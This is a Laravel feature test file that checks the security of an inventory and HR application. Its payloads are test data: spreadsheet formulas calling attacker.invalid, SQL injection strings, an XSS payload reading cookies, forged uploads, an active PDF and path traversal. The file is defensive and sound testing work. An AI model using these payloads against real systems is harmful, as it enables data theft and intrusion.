<?php

namespace Tests\Feature;

use App\Exports\CandidatosExport;
use App\Exports\EquiposExport;
use App\Mail\WelcomeUserMail;
use App\Models\Candidato;
use App\Models\Equipo;
use App\Models\NotificationEmail;
use App\Models\User;
use Illuminate\Auth\Notifications\ResetPassword;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Hash;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Mail;
use Illuminate\Support\Facades\Notification;
use Illuminate\Support\Facades\Queue;
use Illuminate\Support\Facades\Storage;
use Maatwebsite\Excel\Facades\Excel;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;
use Tests\TestCase;

/** Bounded attack simulations. SQLite in memory, fake files, no external delivery. */
class SecurityAuditTest extends TestCase
{
    use RefreshDatabase;

    protected function setUp(): void
    {
        parent::setUp();
        Http::preventStrayRequests();
        Mail::fake();
        Notification::fake();
        Queue::fake();
        Storage::fake('local');
    }

    public function test_read_only_inventory_user_cannot_redirect_notifications_to_an_attacker(): void
    {
        $recipient = NotificationEmail::create(['email' => 'internal@example.test']);
        $count = NotificationEmail::count();
        $this->actingAs(User::factory()->create(['can_crear' => false, 'can_editar' => false, 'can_eliminar' => false]));
        $this->post('/notificacion-correos', ['email' => 'attacker@example.test'])->assertForbidden();
        $this->delete('/notificacion-correos/'.$recipient->id)->assertForbidden();
        $this->assertDatabaseCount('notification_emails', $count);
        $this->assertDatabaseHas('notification_emails', ['id' => $recipient->id]);
        $this->assertDatabaseMissing('notification_emails', ['email' => 'attacker@example.test']);
    }

    public function test_equipment_export_never_executes_attacker_controlled_formulas(): void
    {
        $payload = '=HYPERLINK("https://attacker.invalid/collect","abrir")';
        Equipo::factory()->create(['nombre' => $payload, 'numero_serie' => '001234']);
        $export = new EquiposExport(Equipo::query(), ['nombre', 'numero_serie'], ['nombre' => 'Nombre', 'numero_serie' => 'Serie'], 'id', 'asc');
        $sheet = $this->workbook($export)->getActiveSheet();
        $this->assertSame(DataType::TYPE_STRING, $sheet->getCell('A2')->getDataType());
        $this->assertSame($payload, $sheet->getCell('A2')->getValue());
        $this->assertSame('001234', $sheet->getCell('B2')->getValue());
    }

    public function test_candidate_export_treats_cv_payloads_as_text(): void
    {
        $payload = '=WEBSERVICE("https://attacker.invalid/collect")';
        $this->candidate(['first_name' => $payload]);
        $sheet = $this->workbook(new CandidatosExport)->getActiveSheet();
        $this->assertSame(DataType::TYPE_STRING, $sheet->getCell('A10')->getDataType());
        $this->assertSame($payload, $sheet->getCell('A10')->getValue());
    }

    public function test_reset_response_does_not_reveal_whether_an_account_exists(): void
    {
        $user = User::factory()->create();
        $known = $this->from('/forgot-password')->post('/forgot-password', ['email' => $user->email]);
        $status = session('status');
        $known->assertRedirect('/forgot-password')->assertSessionHasNoErrors();
        session()->flush();
        $this->from('/forgot-password')->post('/forgot-password', ['email' => 'absent@example.test'])
            ->assertRedirect('/forgot-password')->assertSessionHasNoErrors()->assertSessionHas('status', $status);
        Notification::assertSentTo($user, ResetPassword::class);
    }

    public function test_welcome_email_contains_a_reset_link_instead_of_the_password(): void
    {
        $password = 'NeverMailThisPassword123!';
        $this->actingAs(User::factory()->create(['is_super_admin' => true]));
        $this->post('/usuarios', ['name' => 'Invitado', 'email' => 'invited@example.test', 'password' => $password])
            ->assertSessionHasNoErrors();
        Mail::assertSent(WelcomeUserMail::class, function ($mail) use ($password) {
            $html = $mail->render();
            $this->assertStringNotContainsString($password, $html);
            $this->assertStringContainsString('/reset-password/', $html);
            $this->assertStringNotContainsString($password, serialize($mail));

            return true;
        });
    }

    public function test_login_and_private_pages_have_security_headers_and_no_store(): void
    {
        foreach (['/login', '/forgot-password', '/postular'] as $url) {
            $response = $this->get($url)->assertOk();
            $response->assertHeader('X-Content-Type-Options', 'nosniff')->assertHeader('X-Frame-Options', 'DENY');
            $this->assertStringContainsString("frame-ancestors 'none'", $response->headers->get('Content-Security-Policy', ''));
            $this->assertStringContainsString('no-store', $response->headers->get('Cache-Control', ''));
        }
        $this->actingAs(User::factory()->create(['can_manage_hr' => true]));
        foreach (['/rrhh', '/usuarios', '/profile', '/equipos/metrics'] as $url) {
            $response = $this->get($url);
            $this->assertStringContainsString('no-store', $response->headers->get('Cache-Control', ''), $url);
        }
    }

    public function test_host_header_cannot_poison_generated_links(): void
    {
        $this->app['env'] = 'production';
        $this->get('http://attacker.invalid/login')->assertStatus(400);
    }

    public function test_non_string_reset_token_is_rejected_without_a_server_error(): void
    {
        $this->postJson('/reset-password', ['email' => 'victim@example.test', 'token' => ['forged'], 'password' => 'password123', 'password_confirmation' => 'password123'])
            ->assertUnprocessable()->assertJsonValidationErrors('token');
    }

    public function test_non_string_cv_is_rejected_without_a_server_error(): void
    {
        $this->postJson('/postular', ['applied_position' => 'informatica', 'cv' => 'not-an-upload'])
            ->assertUnprocessable()->assertJsonValidationErrors('cv');
        $this->assertDatabaseCount('candidatos', 0);
    }

    public function test_non_string_inventory_parameters_are_rejected_without_server_errors(): void
    {
        $this->actingAs(User::factory()->create(['can_crear' => true]));
        foreach (['search', 'estado', 'tipo', 'ordenar_por', 'departamento'] as $field) {
            $this->getJson('/dashboard?'.http_build_query([$field => ['forged']]))->assertUnprocessable();
        }
        $this->getJson('/equipos/export?'.http_build_query(['columns' => [['nested']]]))->assertUnprocessable();
        $this->postJson('/equipos', ['tipo' => 'Computador', 'marca' => 'Dell', 'estado' => 'Bueno', 'pantalla_externa' => ['SI']])
            ->assertUnprocessable()->assertJsonValidationErrors('pantalla_externa');
    }

    public function test_sql_injection_does_not_expand_search_results_or_destroy_tables(): void
    {
        Equipo::factory()->create();
        $this->candidate();
        $this->actingAs(User::factory()->create(['can_manage_hr' => true]));
        foreach (["' OR 1=1 --", "'; DROP TABLE users; --"] as $payload) {
            $this->getJson('/equipos/metrics?'.http_build_query(['search' => $payload]))->assertOk()->assertJsonPath('total', 0);
            $this->get('/rrhh?'.http_build_query(['search' => $payload]))->assertOk()
                ->assertViewHas('candidatos', fn ($rows) => $rows->total() === 0);
        }
        $this->assertDatabaseCount('users', 1);
        $this->assertDatabaseCount('equipos', 1);
    }

    public function test_stored_xss_is_escaped_in_cards_details_and_polling_fragments(): void
    {
        $payload = '<img src=x onerror=alert(document.cookie)>';
        $candidate = $this->candidate(['first_name' => $payload, 'technical_skills' => [$payload], 'cv_processing_status' => 'completed']);
        $this->actingAs(User::factory()->create(['can_manage_hr' => true]));
        foreach (['/rrhh', '/rrhh/candidatos/'.$candidate->id.'/detalles'] as $url) {
            $this->get($url)->assertOk()->assertDontSee($payload, false)->assertSee(e($payload), false);
        }
        $html = $this->getJson('/rrhh/candidatos/progreso?'.http_build_query(['ids' => [$candidate->id]]))
            ->assertOk()->json('candidates.'.$candidate->id.'.row_html');
        $this->assertStringNotContainsString($payload, $html);
        $this->assertStringContainsString(e($payload), $html);
    }

    public function test_csrf_is_enforced_for_authenticated_and_public_writes(): void
    {
        // Laravel skips CSRF in unit tests by default: explicitly enable it here.
        $this->app['env'] = 'security-testing';
        $candidate = $this->candidate();
        $this->actingAs(User::factory()->create(['can_manage_hr' => true]));
        $this->patchJson('/rrhh/candidatos/'.$candidate->id.'/status', ['status' => 'contratado'])->assertStatus(419);
        $this->postJson('/postular', ['applied_position' => 'informatica'])->assertStatus(419);
        $this->withSession(['_token' => 'known-test-token'])->withHeader('X-CSRF-TOKEN', 'known-test-token')
            ->patchJson('/rrhh/candidatos/'.$candidate->id.'/status', ['status' => 'entrevista'])->assertOk();
        $this->assertSame('entrevista', $candidate->fresh()->status);
    }

    public function test_an_equipment_user_cannot_access_or_modify_hr_objects_even_by_head(): void
    {
        $candidate = $this->candidate();
        $this->actingAs(User::factory()->create(['can_manage_hr' => false]));
        foreach (['/rrhh', '/rrhh/candidatos/export', '/rrhh/candidatos/'.$candidate->id.'/cv', '/rrhh/candidatos/'.$candidate->id.'/detalles'] as $url) {
            $this->getJson($url)->assertForbidden();
            $this->head($url)->assertForbidden();
        }
        $this->patchJson('/rrhh/candidatos/'.$candidate->id.'/status', ['status' => 'contratado'])->assertForbidden();
        $this->deleteJson('/rrhh/candidatos/'.$candidate->id)->assertForbidden();
        $this->assertDatabaseHas('candidatos', ['id' => $candidate->id, 'status' => 'nuevo']);
    }

    public function test_forged_uploads_and_oversized_files_are_rejected_without_dispatch(): void
    {
        foreach ([
            UploadedFile::fake()->createWithContent('photo.jpg', '<?php echo "attack"; ?>'),
            UploadedFile::fake()->createWithContent('cv.pdf', '<svg onload="alert(1)"></svg>'),
            UploadedFile::fake()->image('too-large.png')->size(2049),
        ] as $file) {
            $this->postJson('/postular', ['applied_position' => 'informatica', 'cv' => $file])
                ->assertUnprocessable()->assertJsonValidationErrors('cv');
        }
        $this->assertDatabaseCount('candidatos', 0);
        $this->assertSame([], Storage::disk('local')->allFiles());
        Queue::assertNothingPushed();
    }

    public function test_private_cv_response_sandboxes_active_document_content(): void
    {
        Storage::disk('local')->put('cvs/active.pdf', "%PDF-1.4\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\nendobj\n%%EOF");
        $candidate = $this->candidate(['cv_file_path' => 'cvs/active.pdf']);
        $this->get('/rrhh/candidatos/'.$candidate->id.'/cv')->assertRedirect('/login');
        $this->actingAs(User::factory()->create(['can_manage_hr' => true]));
        $response = $this->get('/rrhh/candidatos/'.$candidate->id.'/cv')->assertOk();
        $this->assertStringContainsString('sandbox', $response->headers->get('Content-Security-Policy', ''));
        $this->assertStringContainsString('no-store', $response->headers->get('Cache-Control', ''));
    }

    public function test_private_file_traversal_is_rejected(): void
    {
        Storage::disk('local')->put('sentinel.txt', 'private sentinel');
        $candidate = $this->candidate(['cv_file_path' => 'cvs/../sentinel.txt']);
        $this->actingAs(User::factory()->create(['can_manage_hr' => true]));
        $this->get('/rrhh/candidatos/'.$candidate->id.'/cv')->assertNotFound();
        $this->delete('/rrhh/candidatos/'.$candidate->id)->assertSessionHasErrors('candidato');
        Storage::disk('local')->assertExists('sentinel.txt');
    }

    public function test_password_change_invalidates_an_existing_session(): void
    {
        $user = User::factory()->create();
        $this->post('/login', ['email' => $user->email, 'password' => 'password'])->assertRedirect();
        $this->get('/profile')->assertOk();
        User::whereKey($user->id)->update(['password' => Hash::make('a-new-password')]);
        auth()->forgetGuards();
        $this->get('/profile')->assertRedirect('/login');
        $this->assertGuest();
    }

    public function test_login_brute_force_is_limited_and_registration_is_closed(): void
    {
        $user = User::factory()->create();
        for ($i = 0; $i < 5; $i++) {
            $this->postJson('/login', ['email' => $user->email, 'password' => 'wrong'])->assertUnprocessable();
        }
        $this->postJson('/login', ['email' => $user->email, 'password' => 'password'])->assertUnprocessable();
        $this->assertGuest();
        $this->get('/register')->assertNotFound();
        $this->post('/register', ['is_super_admin' => true])->assertNotFound();
    }

    public function test_public_upload_rate_limit_is_bounded(): void
    {
        for ($i = 0; $i < 5; $i++) {
            $this->postJson('/postular', [])->assertUnprocessable();
        }
        $this->postJson('/postular', [])->assertStatus(429)->assertHeader('Retry-After');
    }

    public function test_seeders_do_not_create_accounts_with_known_credentials(): void
    {
        $count = User::count();
        $this->seed(\Database\Seeders\UserSeeder::class);
        $this->assertDatabaseCount('users', $count);
        $this->assertDatabaseMissing('users', ['email' => 'admin@admin.com']);
    }

    public function test_known_example_credentials_cannot_be_used_to_log_in(): void
    {
        User::factory()->create(['email' => 'admin@admin.com', 'password' => '12345678', 'is_super_admin' => true]);
        $this->postJson('/login', ['email' => 'admin@admin.com', 'password' => '12345678'])
            ->assertUnprocessable()->assertJsonValidationErrors('email');
        $this->assertGuest();
        $this->artisan('security:check')->expectsOutputToContain('credenciales de ejemplo')->assertFailed();
    }

    public function test_cli_can_rotate_a_weak_password_without_changing_permissions(): void
    {
        $user = User::factory()->create(['email' => 'admin@admin.com', 'password' => '12345678', 'is_super_admin' => false, 'can_manage_hr' => true, 'can_manage_equipment' => false]);
        $this->artisan('security:create-admin', ['email' => $user->email, '--reset' => true])
            ->expectsQuestion('Contraseña (al menos 12 caracteres)', 'Unique-Safe-Secret-2026!')
            ->expectsQuestion('Confirmar contraseña', 'Unique-Safe-Secret-2026!')
            ->assertSuccessful();
        $user->refresh();
        $this->assertTrue(Hash::check('Unique-Safe-Secret-2026!', $user->password));
        $this->assertFalse($user->isSuperAdmin());
        $this->assertTrue($user->can_manage_hr);
        $this->assertFalse($user->can_manage_equipment);
        $this->artisan('security:check')->assertSuccessful();
    }

    public function test_password_reset_is_rate_limited_even_when_the_attacker_changes_emails(): void
    {
        for ($i = 0; $i < 5; $i++) {
            $this->post('/forgot-password', ['email' => 'absent'.$i.'@example.test'])->assertRedirect();
        }
        $this->post('/forgot-password', ['email' => 'other@example.test'])->assertStatus(429);
        Notification::assertNothingSent();
    }

    public function test_missing_csrf_on_user_management_and_inventory_cannot_change_data(): void
    {
        $this->app['env'] = 'security-testing';
        $equipment = Equipo::factory()->create();
        $target = User::factory()->create(['can_manage_hr' => false]);
        $this->actingAs(User::factory()->create(['is_super_admin' => true]));
        $this->putJson('/usuarios/'.$target->id, ['name' => 'Injected', 'email' => $target->email, 'can_manage_hr' => true])->assertStatus(419);
        $this->deleteJson('/equipos/'.$equipment->id)->assertStatus(419);
        $this->assertFalse($target->fresh()->can_manage_hr);
        $this->assertNotNull($equipment->fresh());
    }

    public function test_photo_idor_cannot_read_or_delete_another_equipments_photo(): void
    {
        $equipment = Equipo::factory()->create();
        $other = Equipo::factory()->create();
        $image = UploadedFile::fake()->image('security.png');
        Storage::disk('local')->put('equipos/security.png', file_get_contents($image->getRealPath()));
        $photo = $other->fotos()->create(['ruta' => 'equipos/security.png']);
        $this->actingAs(User::factory()->create(['can_editar' => true]));
        $this->get('/equipos/'.$equipment->id.'/fotos/'.$photo->id)->assertNotFound();
        $this->delete('/equipos/'.$equipment->id.'/fotos/'.$photo->id)->assertNotFound();
        Storage::disk('local')->assertExists($photo->ruta);
        $this->assertNotNull($photo->fresh());
    }

    public function test_unauthorized_users_cannot_grant_themselves_permissions(): void
    {
        $user = User::factory()->create(['can_manage_hr' => false]);
        $this->actingAs($user);
        $this->putJson('/usuarios/'.$user->id, ['name' => $user->name, 'email' => $user->email, 'is_super_admin' => true, 'can_manage_hr' => true])->assertForbidden();
        $this->patch('/profile', ['name' => $user->name, 'email' => $user->email, 'is_super_admin' => true, 'can_manage_hr' => true])->assertSessionHasNoErrors();
        $this->assertFalse($user->fresh()->isSuperAdmin());
        $this->assertFalse($user->fresh()->can_manage_hr);
    }

    public function test_production_https_sends_hsts_and_secure_httponly_session_cookie(): void
    {
        $this->app['env'] = 'production';
        config(['session.secure' => true]);
        $response = $this->get('https://localhost/login')->assertOk()->assertHeader('Strict-Transport-Security', 'max-age=31536000');
        $cookie = collect($response->headers->getCookies())->first(fn ($cookie) => $cookie->getName() === config('session.cookie'));
        $this->assertNotNull($cookie);
        $this->assertTrue($cookie->isSecure());
        $this->assertTrue($cookie->isHttpOnly());
        $this->assertSame('lax', $cookie->getSameSite());
    }

    public function test_long_and_multibyte_passwords_produce_validation_errors_instead_of_hashing_errors(): void
    {
        $this->actingAs(User::factory()->create(['is_super_admin' => true]));
        foreach ([str_repeat('a', 73), str_repeat('é', 37)] as $password) {
            $this->postJson('/usuarios', ['name' => 'Boundary', 'email' => 'boundary@example.test', 'password' => $password])
                ->assertUnprocessable()->assertJsonValidationErrors('password');
            $this->putJson('/password', ['current_password' => 'password', 'password' => $password, 'password_confirmation' => $password])
                ->assertUnprocessable()->assertJsonValidationErrors('password');
        }
        $this->assertDatabaseMissing('users', ['email' => 'boundary@example.test']);
    }

    public function test_revoking_database_sessions_preserves_only_the_explicit_current_session(): void
    {
        $user = User::factory()->create();
        $other = User::factory()->create();
        foreach (['current' => $user, 'stolen' => $user, 'other' => $other] as $id => $owner) {
            \Illuminate\Support\Facades\DB::table('sessions')->insert(['id' => $id, 'user_id' => $owner->id, 'payload' => '', 'last_activity' => time()]);
        }
        config(['session.driver' => 'database']);
        app(\App\Services\RevokeUserSessions::class)->revoke($user, 'current');
        $this->assertDatabaseHas('sessions', ['id' => 'current']);
        $this->assertDatabaseHas('sessions', ['id' => 'other']);
        $this->assertDatabaseMissing('sessions', ['id' => 'stolen']);
        app(\App\Services\RevokeUserSessions::class)->revoke($user);
        $this->assertDatabaseMissing('sessions', ['id' => 'current']);
    }

    public function test_password_arrays_cannot_crash_confirmation_update_or_account_deletion(): void
    {
        $user = User::factory()->create();
        $this->actingAs($user);
        $this->postJson('/confirm-password', ['password' => ['forged']])->assertUnprocessable();
        $this->putJson('/password', ['current_password' => ['forged'], 'password' => 'new-password', 'password_confirmation' => 'new-password'])
            ->assertUnprocessable()->assertJsonValidationErrors('current_password');
        $this->deleteJson('/profile', ['password' => ['forged']])->assertUnprocessable()->assertJsonValidationErrors('password');
        $this->assertNotNull($user->fresh());
        $this->assertTrue(Hash::check('password', $user->fresh()->password));
    }

    private function candidate(array $extra = []): Candidato
    {
        return Candidato::create(array_merge(['first_name' => 'Prueba', 'cv_file_path' => 'cvs/test.pdf', 'status' => 'nuevo'], $extra));
    }

    private function workbook($export): \PhpOffice\PhpSpreadsheet\Spreadsheet
    {
        $path = tempnam(sys_get_temp_dir(), 'security-xlsx-');
        try {
            file_put_contents($path, Excel::raw($export, \Maatwebsite\Excel\Excel::XLSX));

            return IOFactory::load($path);
        } finally {
            @unlink($path);
        }
    }
}
